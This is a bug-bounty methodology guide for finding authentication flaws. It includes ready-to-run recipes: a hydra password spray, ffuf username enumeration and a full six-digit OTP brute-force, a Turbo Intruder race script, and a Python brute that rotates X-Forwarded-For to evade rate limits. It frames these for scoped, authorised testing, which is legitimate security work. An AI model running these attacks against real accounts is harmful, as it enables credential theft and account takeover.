# Methodology & Tooling

A repeatable end-to-end workflow for hunting authentication bugs, plus the tools that make
each step fast. Works for a single app or a wide bug-bounty scope. Legend: `‹…›` placeholder
· `⚑` gotcha · `★` high-signal.

---

## End-to-end workflow

### 1. Map every auth surface
- Proxy everything through **Burp** (or Caido/ZAP). Walk the whole app as a logged-out and
  logged-in user; register, log in, reset, change email/phone, enable/disable 2FA, log out.
- **Enumerate transport variants** of each surface: `/api/v1|v2|v3`, `/mobile`, `/partner`,
  `/internal`, `/beta`, `/legacy`, GraphQL, WebSocket. Pull them from JS bundles, source
  maps (`*.js.map`), the mobile APK (`jadx`), Swagger/OpenAPI, GraphQL introspection,
  Postman collections. *(owner's checklist §1.5–1.6)*
- For each surface record the **full chain** (`send→resend→verify→next→final`), every
  `Set-Cookie`/redirect, and **what proves the step passed**. Build the valid/invalid/
  missing/wrong-user **behavior matrix** (`01`).

### 2. Enumerate users & pick a credential strategy
- Diff responses (message/status/length/timing) across login, register, reset, change-email
  to find a **username-enumeration oracle** (`02` §1). Tools below.
- Build a user list (enumeration + OSINT email format); choose brute / spray / stuff
  (`02` §2–§4) based on the lockout you characterize next.

### 3. Characterize the limiter (gate on everything)
- One controlled burst → learn the key (IP/account/session/device/endpoint), threshold,
  window, and reset triggers (`08` §0). This decides whether guessing attacks are feasible
  and which bypass to use.

### 4. Attack binding & state
- Walk the catalog (`03`) for the surface: reset flaws (`04`), OTP/2FA (`05`), session
  (`06`), logic/SSO (`07`). Prioritize: *read the code/token*, *remove/flip/replay the
  proof*, *skip the step*, *cross-account the identifier*, *bypass the limit then brute*.

### 5. Escalate to ATO + prove server-side
- Chain to the highest rung (`09`); confirm with a fresh authenticated request /
  before-after state. A UI change is not a bug.

### 6. Document
- Two-account PoC, exact request/response, highest demonstrated impact, remediation
  (`09` checklist).

---

## Tools

### Proxies / manual
- **Burp Suite** — Repeater, **Intruder** (brute/spray/enumeration), **Turbo Intruder**
  (high-rate + single-packet race), **Sequencer** (session-ID entropy), **Collaborator**
  (reset-poisoning OAST / blind token capture), match-&-replace for header injection,
  Logger for diffing enumeration responses.
- **Caido** — fast modern alternative; good automation/replay workflows.
- **ZAP** — free; fuzzer, forced-browse (`spider`+`forced browse`), auth scripts.

### Credential attacks / brute / spray / stuff
- **hydra** — `hydra -L users.txt -p 'Welcome2026!' ‹host› https-post-form "/login:user=^USER^&pass=^PASS^:Invalid"` (spraying: one `-p`, many `-L`).
- **patator** — flexible modules, good response-diff filtering.
- **ffuf / wfuzz** — HTTP fuzzers for OTP/code brute and enumeration (see recipes).
- **medusa / ncrack** — alternative brute engines.
- **cupp / pydictor** — targeted/policy-shaped wordlist generation.
- **SecLists** — `Passwords/`, `Usernames/`, `Default-Credentials/`.

### Enumeration helpers
- **kerbrute** (AD/O365 user enum/spray), **o365spray**, **MailSniper** — enterprise.
- Burp Intruder sorting by **status / length / response time**; the **Logger++**/compare
  tools for subtle diffs.

### Tokens / JWT / crypto
- **jwt_tool** — `-M at` (alg:none), `-C -d wordlist` (crack HS256), `-T` (tamper claims),
  `kid`/`jku` tests. (Full JWT depth: `jwt` skill.)
- **hashcat** — `-m 16500` JWT, offline crack of leaked password/remember-me hashes.
- **oathtool** — generate TOTP from a leaked secret to confirm a TOTP-secret-leak finding.

### Mobile (for mobile/legacy API discovery)
- **jadx / apktool** — decompile; grep `otp|verify|mfa|secret|http://|/api/`.
- **Frida / Objection** — SSL-unpin, hook the verify method, bypass local/biometric gates.
- **MobSF** — static/dynamic triage.

### Reset-poisoning / OAST
- **Burp Collaborator** / **interactsh** — capture the victim's click carrying the reset
  token when the link host is poisoned (`04`).

---

## Recipes

### Username enumeration (Intruder / ffuf)
```bash
# ffuf: flag users whose login response differs in size
ffuf -u https://‹host›/login -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'username=FUZZ&password=WrongPass!123' \
  -w users.txt -of csv -o enum.csv        # then sort by response length/time
```
```bash
# timing oracle amplifier — over-long password so only real users burn hash time
ffuf -u https://‹host›/login -X POST -H 'Content-Type: application/json' \
  -d '{"username":"FUZZ","password":"'"$(python3 -c 'print("A"*8000)')"'"}' \
  -w users.txt -maxtime-job 0 -v           # compare per-request latency
```

### OTP / code brute (ffuf, respect program rate)
```bash
seq -w 0 999999 > otp.txt
ffuf -u https://‹host›/api/verify-otp -X POST \
  -H 'Content-Type: application/json' \
  -d '{"email":"‹victim›","otp":"FUZZ"}' \
  -w otp.txt -fr 'invalid|incorrect|expired' -rate 10
```

### Burp Intruder — 6-digit OTP
```text
POST /api/verify-otp ...   {"email":"‹victim›","otp":"§000000§"}
Payload type: Numbers, 0–999999, min/max integer digits 6, pad with leading zeros.
Grep-Match: "success":true | "verified":true | Set-Cookie | token
Resource pool: 1–5 concurrent (respect the program).
```

### Turbo Intruder — single-packet race (OTP / rate-limit bypass) ★
```python
# race-single-packet-attack style: all requests land together, beating the counter
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)          # HTTP/2 single-packet
    for i in range(20):
        engine.queue(target.req, gate='go')
    engine.openGate('go')

def handleResponse(req, interesting):
    if 'success' in req.response or 'Set-Cookie' in req.response:
        table.add(req)
```
⚑ Requires HTTP/2 on the target; incompatible with HTTP/1 (use last-byte sync there).
[PortSwigger — single-packet attack](https://portswigger.net/research/the-single-packet-attack-making-remote-race-conditions-local).

### Python — header-rotation brute (per-IP limit bypass)
```python
import requests, random
url = "https://‹host›/api/verify-otp"
for code in range(1000000):
    h = {"Content-Type": "application/json",
         "X-Forwarded-For": f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"}
    r = requests.post(url, json={"email": "‹victim›", "otp": f"{code:06d}"}, headers=h, timeout=10)
    if '"success":true' in r.text or ("token" in r.text and r.status_code == 200):
        print("HIT", code); break
```

### Python — parallel race (library-based, when single-packet isn't available)
```python
import asyncio, aiohttp
async def attempt(s, code, barrier):
    await barrier.wait()
    async with s.post("https://‹host›/api/verify-otp",
                      json={"email":"‹victim›","otp":code}) as r:
        return r.status, await r.text()
async def main():
    b = asyncio.Barrier(20)
    async with aiohttp.ClientSession() as s:
        print(await asyncio.gather(*[attempt(s,"123456",b) for _ in range(20)]))
asyncio.run(main())
```

### Session-entropy check
```text
Burp → send ~500 captured session tokens to Sequencer → Analyze → check bits of entropy.
Low/structured → predictable session ID (`06` §2).
```

---

## Scaling across a wide scope (bug bounty)

```
subdomains → live hosts → find every login/reset/signup/2FA endpoint (+ mobile/legacy/API/GraphQL)
   → enumerate users on the least-uniform side-flow (reset/register)
   → characterize each limiter (one burst)
   → spray 1–3 passwords across the user list under lockout
   → on each surface: read-the-token → remove/flip/replay → step-skip → cross-account → limit-bypass+brute
   → chain any acceptance to a two-account ATO, confirm server-side, report highest rung
```

> ⚑ A scanner "login works / 200 OK" is not a finding. Every candidate needs manual
> server-side confirmation (a working session, a flipped flag) before you report. Keep all
> activity in scope, use your own accounts, cap volume, and respect program rate limits and
> out-of-scope lists.

Sources: [PortSwigger — Authentication](https://portswigger.net/web-security/authentication),
[race conditions](https://portswigger.net/web-security/race-conditions),
[single-packet attack](https://portswigger.net/research/the-single-packet-attack-making-remote-race-conditions-local),
[OWASP WSTG — Authentication & Session Management](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/),
plus the owner's OTP-Bypass Master Checklist (§16 automation recipes).
